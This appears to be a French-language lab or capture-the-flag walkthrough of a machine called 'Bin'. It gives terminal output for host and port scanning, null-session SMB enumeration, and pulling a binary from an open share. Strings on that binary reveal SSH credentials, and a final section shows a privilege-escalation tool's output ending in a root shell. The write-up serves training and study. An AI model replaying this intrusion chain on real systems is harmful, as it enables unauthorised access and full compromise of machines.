# Bin

## 🖥️ **rNET**

Découverte d’hotes

```
┌──[m0rph3u5@parrot]─[~/Scripts]
└──╼ $sudo ./rNET.sh 
                                               
░       ░░░   ░░░  ░░        ░░        ░
▒  ▒▒▒▒  ▒▒    ▒▒  ▒▒  ▒▒▒▒▒▒▒▒▒▒▒  ▒▒▒▒
▓       ▓▓▓  ▓  ▓  ▓▓      ▓▓▓▓▓▓▓  ▓▓▓▓
█  ███  ███  ██    ██  ███████████  ████
█  ████  ██  ███   ██        █████  ████
                                                   
                                                
by M0rPH3U53

🔍 Scan ARP...100%
 
[+] Hotes 
 
┌────────────────┬───────────────────┬──────────────────────────────┐
│       🖥️       │         ⚙️        │              🏭              │
├────────────────┼───────────────────┼──────────────────────────────┤
│ 192.168.56.1   │ 0a:00:27:00:00:00 │ Unknown vendor               │
│ 192.168.56.2   │ 08:00:27:06:49:51 │ PCS Systemtechnik GmbH       │
│ 192.168.56.254 │ 08:00:27:05:87:b3 │ PCS Systemtechnik GmbH       │
└────────────────┴───────────────────┴──────────────────────────────┘
 
[+] Total: 3
```

&nbsp;

## <span style="color: #dddddd;">👁️</span> **Massap**

Scan de port

```
┌─[m0rph3u5@parrot]─[~/Documents]
└──╼ $sudo ./massap.sh

   *                                
 (  `                               
 )\))(      )             )         
((_)()\  ( /(  (   (   ( /(  `  )   
(_()((_) )(_)) )\  )\  )(_)) /(/(   
|  \/  |((_)_ ((_)((_)((_)_ ((_)_\  
| |\/| |/ _` |(_-<(_-</ _` || '_ \) 
|_|  |_|\__,_|/__//__/\__,_|| .__/  
                            |_|     

by M0rPH3U53
      
[i] IP: 192.168.56.254
[i] Rate: 1000
 
🔥 Masscan 192.168.56.254...100%
👁️ Nmap 192.168.56.254...100%
 
[+] 22/tcp open
[+] 445/tcp open
[+] 139/tcp open
 
📋 Rapport --> /home/m0rph3u5/Massap
```

&nbsp;

## **🖥️ SMBMap**

Partage & fichier disponible sur le samba

```
┌─[m0rph3u5@parrot]─[~]
└──╼ $smbmap -H 192.168.56.254

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 0 authenticated session(s)                                                          
                                                                                                                             
[+] IP: 192.168.56.254:445	Name: 192.168.56.254      	Status: NULL Session
    Disk                                                  	Permissions	Comment
    ----                                                  	-----------	-------
    partages                                          	READ ONLY	partage
    print$                                            	NO ACCESS	Printer Drivers
    IPC$                                              	NO ACCESS	IPC Service (Samba 4.22.11-Debian-4.22.11+dfsg-0+deb13u3)
[*] Closed 1 connections                                                                                                   
```

&nbsp;

```
┌─[m0rph3u5@parrot]─[~]
└──╼ $smbmap -H 192.168.56.254 -r partages

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 0 authenticated session(s)                                                          
                                                                                                                             
[+] IP: 192.168.56.254:445	Name: 192.168.56.254      	Status: NULL Session
    Disk                                                  	Permissions	Comment
    ----                                                  	-----------	-------
    partages                                          	READ ONLY	partage
    ./partages
    dr--r--r--                0 Sat Dec 26 21:29:08 2026	.
    dr--r--r--                0 Sat Dec 26 21:29:08 2026	..
    fr--r--r--            15864 Sat Dec 26 20:53:15 2026	ssh
    print$                                            	NO ACCESS	Printer Drivers
    IPC$                                              	NO ACCESS	IPC Service (Samba 4.22.11-Debian-4.22.11+dfsg-0+deb13u3)
[*] Closed 1 connections                                                                        
```

&nbsp;

```
┌─[m0rph3u5@parrot]─[~]
└──╼ $smbmap -H 192.168.56.254 --download 'partages\ssh'

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 0 authenticated session(s)                                                          
[+] Starting download: partages\ssh (15864 bytes)
[+] File output to: /home/m0rph3u5/192.168.56.254-partages_ssh
[*] Closed 1 connections                                                            
```

&nbsp;

## **<span style="color: #dddddd;">🐾</span> Binaire**

Inspection du contenu

```
┌─[m0rph3u5@parrot]─[~]
└──╼ $strings 192.168.56.254-partages_ssh | grep "SSH"
[+] SSH = user:notfound

```

&nbsp;

## **🛰️ fullEx**

Élévation de privilège

**GlibChit**

```
user@bin:~/fullEx$ ./fullEx.sh -GlibChit
[*] arch=x64 uid=1001 euid=1001
[*] runtime dir: /var/tmp (suid-safe filesystem)
[*] warning trigger: lang=de, locale=fr_FR.utf8, prefix=76
[*] warning heap calibration: total=12000 residual_offset=2412
[*] warning target runuser: 9 stable self-modifying chain(s)
[*] warning target restricted: 9 stable self-modifying chain(s)
[+] warning-path bypass discovered: mode=bool su_base=0x7ffd370ad040 main_rsp=0x7ffd370acd30
    runuser: target=main_rsp+0x540 write8=0x1 via arg70->slot80 (slot initial off range main_rsp+0x5a0..+0x5a0)
    restricted: target=main_rsp+0x54b write8=0x0 via arg23->slot41 (slot initial off range main_rsp+0x250..+0x250)
[*] warning M guess=0xfdb0, payload=321B, output~66305B/attempt, usable=4043/4096, expected ~1/4096 attempts (12-bit stack guess, no PIE guess)
[*] concurrent workers=32, child timeout=0.12s, warnx auth-bypass mode (no PIE guess)
[*] 512 attempts, 14.6s, 35 attempts/s, active=0
[+] success after 973 attempts (27.5s, 35 attempts/s)
uid=0(root) gid=0(root) groups=0(root)
[+] artifact: /var/tmp/.cache-9cf62c855af8.bin
[+] run: /var/tmp/.cache-9cf62c855af8.bin -p -c 'id'
bash-5.2# bash -i
root@bin:/home/user/fullEx#
```

&nbsp;
